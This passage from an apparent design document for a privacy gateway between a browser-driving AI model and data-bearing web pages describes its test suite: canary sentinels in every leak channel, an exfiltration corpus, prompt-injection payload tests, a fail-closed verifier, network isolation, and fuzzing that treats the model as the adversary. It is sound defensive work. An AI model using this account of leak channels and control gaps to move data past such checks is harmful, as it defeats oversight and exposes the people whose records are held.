`aria-label`) · table headers · option lists · URL host/path/query/fragment ·
download filenames · byte and row counts · page titles · diagnostic and error
messages · status counters · vault size · timing · console and network logs
(excluded) · screenshots (excluded) · **the page's own outbound network**
(§3.16: the browser holds the real rows, so this is a channel whether or not the
model is involved) · the browser vendor's telemetry, autofill and
password-leak-check endpoints.

### 7.2 Canary corpus
A page that plants a unique, detector-invisible sentinel in **every** channel
above. CI asserts zero sentinels in the outbound transcript. Any new channel
without a sentinel is a CI failure.

### 7.3 Control-execution manifest *(built)*
Each render reports which controls fired — detector hits, prewarm passes and
strings, LLM calls, sticky-vault hits, substring substitutions, slot and shape
cohorts, registry approvals and pending candidates, prose words, egress blocks,
verifier rejections — via `gwc __manifest`, and the canary sweep asserts them.
This is the test that would have caught §3.6.

Two things it taught immediately:

- **Assert on the cold render.** The first version asserted after a second
  render, by which point every string is cached and there is legitimately
  nothing to prewarm. It reported a control as broken that was merely idle.
- **Do not integration-assert an LLM-dependent control.** `slot_cohort` only
  fires when the classifier judges some cell harmless for its neighbours to
  condemn — and qwen called even a bare `open` data, so there was nothing to
  condemn. That assertion is flaky by construction; it belongs in
  `cohort_test.py` against a scripted classifier, where it is deterministic.
  The canary for that column still checks the output, which is the part that
  matters.

The manifest also earned its keep on its first real run by showing
`verifier_rejections: 1`, which turned out to be three encoder/verifier
disagreements — two tokenizer artefacts and **one real channel the canary
corpus had missed: query *keys***. `?IngridVandenberghe=1` would have carried a
record across. Keys now go through the registry like any other page-supplied
literal, and the corpus has a canary for them.

### 7.4 Utility benchmark
The blind-harvest task on a freshly seeded portal: exports found / exports
existing, by gate type. Currently 48/48. Any boundary change must keep it.

### 7.5 Operating metrics
Cold-page latency, warm-page latency, strings judged per page, cache hit rate,
review queue depth, verifier rejection rate (should be zero in steady state —
a non-zero rate means the encoder and verifier disagree, which is a bug, not
a defence working).


### 7.6 Golden-render comparison *(built, as a method)*
Any change to the encoder is held byte-for-byte against the renderer it
replaces: stash it, drive a fixed command sequence, freeze the vault, cache and
application seed, restore it, drive again, diff. Run warm — a cold cache
re-judges every string with a non-deterministic local model — and freeze the
site's seed, or every line is noise. This is what made the typed-document
refactor reviewable instead of hopeful.

### 7.7 Exfiltration corpus *(built)*
`experiments/exfil_app.py` + `egress_test.py`: a page that tries four
exfiltration routes against a collector that records what arrives. Run twice —
once without the proxy, which **must** deliver the data, and once behind it,
which must deliver nothing, refuse every attempt, and still carry the
application's own traffic. The control run is the part that makes the test
evidence rather than decoration (§3.18).

### 7.8 Verifier independence *(built)*
`verifyd_test.py`: the verifier refuses plaintext across the socket, ignores
any whitelist its caller tries to supply, records its own verdicts, and fails
closed when killed. `verifier_alive` is in the control manifest and asserted by
the canary sweep, so a run cannot pass by not having been checked.

### 7.9 Approval authority *(built)*
`registry_test.py`: the vault decides about a page literal, the corroboration
rule is enforced there, no operation adds a word to the whitelist, extra
arguments on `consider` are ignored, and hand-writing a name into
`schema.json` while the vault runs changes nothing.

### 7.10 Classification quality *(built)*
`quality_test.py` on `experiments/labelled.json`: deterministic leaks (must be
zero), classifier residual (published, bounded), over-redaction (threshold),
each reported per stage and per path. `packs_test.py` holds every detector to
its own vectors, asserts the kind survives in the configuration as deployed,
and asserts that no pack redacts ordinary interface furniture.

### 7.11 Isolation *(built)*
`netns_test.py`: a command in the namespace has no route to the application's
own port, still drives the gateway over its unix socket, reaches the configured
origin only through the relay and the proxy, is refused for any other host, and
has the refusal counted. Plus the negative control (without the relay, nothing
is reachable) and an assertion of the one constraint this machine imposes
(§3.25). `posture.py` reports enforced / conventional / absent per deployment.

### 7.12 Disclosure modes *(built)*
`strict_test.py` holds strict mode to re-pseudonymising every snapshot, to
rehydrating old tokens anyway, to keeping the verdict sticky while the
pseudonym changes, and to switching ordinals off and the k-anonymity floor on
— and holds relaxed mode to doing none of it, because a mode that is silently
always on is not a mode. `strict_cost.py` walks one site in both modes against
one classifier cache and reports the disclosure difference.

### 7.13 Generated pages *(built)*
`fuzz_test.py`: generated page structures against the invariant that no page
string crosses unmarked, with the classifier's verdict as a parameter so the
worst case can be chosen (§3.32). 60 rounds per configuration by default,
`./fuzz_test.py 500` for a long run. The strings are drawn to include what a
hostile page actually writes: the gateway's own markers and token shapes, the
separators the grammar uses as structure, newlines, and unicode that
normalises.

### 7.14 A real website *(built)*
`live_test.py <origin>`: a gateway of its own against a real site, reporting
pages reached, egress blocks (our bug), verifier rejections (our bug), robots
refusals, the hosts the page tried that the proxy refused, and whether a
disallowed path is actually refused. A generated portal flatters this system;
this is the instrument that does not. Last run: 3 pages, 0 blocks, 0
rejections, 1 request forwarded and 38 refused.

### 7.15 Commands *(built)*
`cmdfuzz_test.py`: random command lines from the model's side of the boundary,
against a gateway of its own, holding the five properties in §3.33. This is
the only instrument here that treats the model as the adversary rather than
the page.

### 7.16 Injection *(built)*
`inject_test.py`: ten payloads in ten registers, reporting withheld / crossed
marked / crossed unmarked, with the one case that is mitigated elsewhere named
rather than counted as withheld. Unmarked crossings are the finding; a marked
crossing is a measured, capped disclosure.

### 7.17 Operations *(built)*
`ops_test.py`: the deployment file is read and the environment overrides it, an
unknown mode refuses to start, rotation keeps the whole history verifiable
across three files, `check` exits 0 when healthy, `metrics` carries counters
and no values, and a `whois` lookup leaves a ledger record while a credential
is never returned.

### 7.18 Ledger integrity *(built)*
`ledger_test.py` rewrites, deletes, reorders, forges and truncates records and
asserts each is caught, including the case that is only caught by an anchor kept
off the machine. `gwl __ledger` reports the live chain's state; the vault is its
only writer and the encoder holds no key.

---

## 8. Open decisions (operator's, not engineering's)

1. **Strict or relaxed pseudonyms** per data class — equality side channel vs
   model effectiveness.
2. **Bucket granularity** for counts and amounts, and a k-anonymity floor.
3. **Registry ownership** — who reviews the queue, and how fast.
4. **Screenshot policy** — currently excluded. Vision-driven apps would need a
   local vision model to describe them inside the boundary.
5. **Legal posture** — pseudonymised data remains personal data for the party
   holding the key. What the provider receives, what the DPA says, and whether a
   DPIA is required. Needs counsel.
6. **Which local model**, and whether to pin a specific quantisation as part of
   the deployment artifact (verdicts change with the model; the cache is keyed by
   string, not by model version — that is a bug to fix in P3).
